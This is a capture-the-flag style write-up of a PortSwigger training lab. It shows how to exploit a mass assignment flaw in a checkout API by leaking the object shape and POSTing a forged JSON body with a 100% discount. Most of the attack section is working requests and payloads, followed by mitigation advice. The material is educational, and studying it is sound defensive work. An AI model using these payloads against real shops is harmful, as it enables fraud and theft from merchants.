# 📘 03 Lab: Exploiting a Mass Assignment Vulnerability

> **Lab URL:** [PortSwigger Web Security Academy](https://portswigger.net/web-security/api-testing/lab-exploiting-mass-assignment-vulnerability)
> **Category:** API testing
> **Difficulty:** 🟡 Practitioner
> **Status:** ✅ Solved

---

## 📋 Lab Description

This lab's checkout flow is backed by a JSON API endpoint (`/api/checkout`) that accepts far more fields than the front end ever sends. The server appears to bind incoming JSON directly onto an internal object — a classic **mass assignment** (a.k.a. auto-binding) vulnerability — meaning any field the object supports can be set by the client, whether or not the UI exposes a way to set it.

By first leaking the full shape of the checkout object (via a simple `GET` request) and then re-submitting it with an extra, normally-hidden `chosen_discount` field set to `100`, the entire order can be checked out for free — without ever applying a valid coupon code.

> **Scope:** This walkthrough is for the intentionally vulnerable PortSwigger training lab only. Do not test these techniques against systems you do not own or have explicit authorization to test.

---

## 🔍 Reconnaissance

### Step 1: Explore the normal application flow

Log in as `wiener`, add the "Lightweight 'l33t' Leather Jacket" to the cart, and check **My Account**. Nothing unusual is visible in the UI itself — just a standard email-update form — so the interesting surface has to be found elsewhere.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_08_17_35" src="https://github.com/user-attachments/assets/d2863968-fbc2-4fd2-90f8-f930f94696b0" />


### Step 2: Fuzz the checkout endpoint's HTTP methods

Send the checkout request to Burp Intruder and fuzz the HTTP verb:

```
§POST§ /api/checkout HTTP/2
Host: <lab-id>.web-security-academy.net
Cookie: session=<session-cookie>
```

`POST` returns `400 Bad Request` with a JSON parsing error — meaning the method is accepted, but the (empty/fuzzed) body isn't valid JSON:

```json
{"error":"Unexpected '}' at [line 1, column 11]"}
```

Every other verb except `GET` returns `404`/`405`.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_08_20_10" src="https://github.com/user-attachments/assets/0f7f165b-79aa-45cb-8d21-2332e85eeee1" />


### Step 3: Confirm with OPTIONS

```
OPTIONS /api/checkout HTTP/2
```
```
HTTP/2 405 Method Not Allowed
Allow: POST, GET
```

This confirms `/api/checkout` supports both reading (`GET`) and submitting (`POST`) an order.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_08_20_25" src="https://github.com/user-attachments/assets/c7ddc4cb-bfac-4ddf-b920-acda302f1fe7" />


### Step 4: Leak the full object shape with GET

Since `GET` is allowed, request it directly — this is the key step that leaks the server's internal data model:

```
GET /api/checkout HTTP/2
```

Response:
```json
{
  "chosen_discount": {
    "percentage": 0
  },
  "chosen_products": [
    {
      "product_id": "1",
      "name": "Lightweight \"l33t\" Leather Jacket",
      "quantity": 1,
      "item_price": 133700
    }
  ]
}
```

This single response reveals two critical things:
1. The checkout object has a **`chosen_discount.percentage`** field that the UI never shows or lets the user set directly (it's presumably only meant to be populated server-side after a valid coupon is applied).
2. The exact JSON shape `POST /api/checkout` expects, including `product_id`, `quantity`, and `item_price` in cents.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_08_20_52" src="https://github.com/user-attachments/assets/ea6f2f4d-612d-488e-801f-486f72fc1599" />


---

## 🚀 Exploitation

### Step 5: Confirm `chosen_products` is required

Try submitting only the discount object:
```json
{
  "chosen_discount": {
    "percentage": 0
  }
}
```

Response:
```json
{"error":"Key order: Key chosen_products: undefined is not an array"}
```

This confirms the server will happily parse and bind whatever top-level keys are present — it's not ignoring unexpected/extra fields, it's requiring and trusting all of them.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_08_23_34" src="https://github.com/user-attachments/assets/0ed72e60-69eb-403f-8204-ad822ae77d5f" />


### Step 6: Submit a full, legitimate-looking request

Re-add the `chosen_products` array exactly as leaked in Step 4, keeping the discount at `0`:

```json
{
  "chosen_discount": { "percentage": 0 },
  "chosen_products": [
    {
      "product_id": "1",
      "name": "Lightweight \"l33t\" Leather Jacket",
      "quantity": 1,
      "item_price": 133700
    }
  ]
}
```

Response:
```
HTTP/2 201 Created
Location: /cart?err=INSUFFICIENT_FUNDS
```

The request is accepted and processed — but the (accurately priced) order can't complete because the account only has `$0.00` in store credit.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_08_24_10" src="https://github.com/user-attachments/assets/21dcae0d-252c-4e28-9d79-ded1f947d5b0" />

### Step 7: Exploit the mass assignment — set the discount to 100%

Resend the exact same request, but change the hidden, UI-inaccessible field discovered in Step 4:

```json
{
  "chosen_discount": { "percentage": 100 },
  "chosen_products": [
    {
      "product_id": "1",
      "name": "Lightweight \"l33t\" Leather Jacket",
      "quantity": 1,
      "item_price": 133700
    }
  ]
}
```

Response:
```
HTTP/2 201 Created
Location: /cart/order-confirmation?order-confirmed=true
```

The order goes through at a 100% discount — effectively free — without ever applying or even having access to a real coupon code.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_08_30_16" src="https://github.com/user-attachments/assets/be4bbf78-475d-4916-9bbb-52eb24571b8b" />


### Step 8: Confirm in the browser

Refreshing the cart shows it's now empty, since the order was successfully placed and completed.

<img width="2559" height="1251" alt="Screenshot_2026-12-19_08_30_00" src="https://github.com/user-attachments/assets/aefb587d-ab0b-41bd-b39c-3c6e05aa82f6" />


---

## 🔄 Attack Flow Summary

| Step | Action | Expected result |
|---|---|---|
| 1–3 | Fuzz `/api/checkout`'s HTTP methods, confirm with `OPTIONS` | `Allow: POST, GET` — the endpoint supports reading and writing |
| 4 | `GET /api/checkout` | Leaks the full internal object, including a hidden `chosen_discount.percentage` field |
| 5 | `POST` with only `chosen_discount` | Confirms `chosen_products` is required and the server binds all submitted fields |
| 6 | `POST` with the full, accurate object (`percentage: 0`) | `201 Created`, but blocked by `INSUFFICIENT_FUNDS` |
| 7 | `POST` with `chosen_discount.percentage` set to `100` | `201 Created`, order confirmed at 100% discount |
| 8 | Check browser | Lab marked as **Solved**; cart is empty after the free order |

---

## 🧠 Key Takeaways

### 1. Root cause

The server deserializes client-supplied JSON directly onto an internal data/business object (classic **mass assignment**), without an allowlist restricting which fields a client is permitted to set. Because `GET` on the same endpoint echoed back the full internal shape — including a discount field with no corresponding UI control — the hidden attack surface was trivial to discover.

### 2. Impact

Any authenticated (or in weaker implementations, unauthenticated) user can manipulate fields that were never meant to be client-controlled — here, applying an arbitrary discount percentage without ever possessing a valid coupon, resulting in free orders. In other contexts, mass assignment commonly enables privilege escalation (e.g. setting `"isAdmin": true` on a profile-update endpoint).

### 3. Mitigation strategies

| Defense | Recommendation |
|---|---|
| **Use explicit allowlists for bindable fields** | Never bind incoming JSON directly onto a full internal/domain object. Define a strict DTO (data transfer object) per endpoint that only contains fields the client is allowed to set. |
| **Never expose server-authoritative fields to clients** | Fields like discounts, prices, roles, or balances should be computed and set exclusively server-side, never accepted as-is from client input — even if they're just "echoed back" in a response. |
| **Avoid leaking internal object shapes** | A `GET` endpoint shouldn't reveal fields that have no legitimate, intended way to be set by the client — doing so hands attackers a map of the mass-assignment attack surface. |
| **Validate business rules server-side, not just schema** | Even if `percentage` must be a number, the server should independently verify that a *valid, currently-applied* coupon or promotion justifies any non-zero discount before honoring it. |
| **Treat all deserialization frameworks' defaults with suspicion** | Many frameworks bind all matching JSON keys onto model objects by default — explicitly configure allow/deny lists rather than relying on defaults. |

---

## 📚 References

- [PortSwigger — API testing](https://portswigger.net/web-security/api-testing)
- [PortSwigger — Exploiting a mass assignment vulnerability (lab)](https://portswigger.net/web-security/api-testing/lab-exploiting-mass-assignment-vulnerability)
- [OWASP — Mass Assignment Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html)

---

## 📸 Screenshots

All screenshots:

1. `01-my-account-page.png` — standard My Account page, no obvious UI hints
2. `02-intruder-method-fuzzing-post.png` — Intruder HTTP-method fuzzing; `POST` returns `400`
3. `03-options-request-allow-header.png` — `OPTIONS` request confirming `Allow: POST, GET`
4. `04-get-checkout-leaks-object.png` — `GET /api/checkout` leaking the full object, including hidden `chosen_discount`
5. `05-missing-chosen-products-error.png` — error confirming `chosen_products` is a required field
6. `06-insufficient-funds-response.png` — valid request accepted (`201`) but blocked by insufficient funds
7. `07-mass-assignment-100-percent-discount.png` — forged request with `chosen_discount.percentage: 100`, order confirmed
8. `08-cart-solved-status.png` — browser cart showing the lab marked as solved
9. `09-lab-solved-banner.png` — "Congratulations, you solved the lab!" banner

> 📝 **Author:** Saber Hasan Swoyon
> 📅 **Date solved:** 2026-12-19
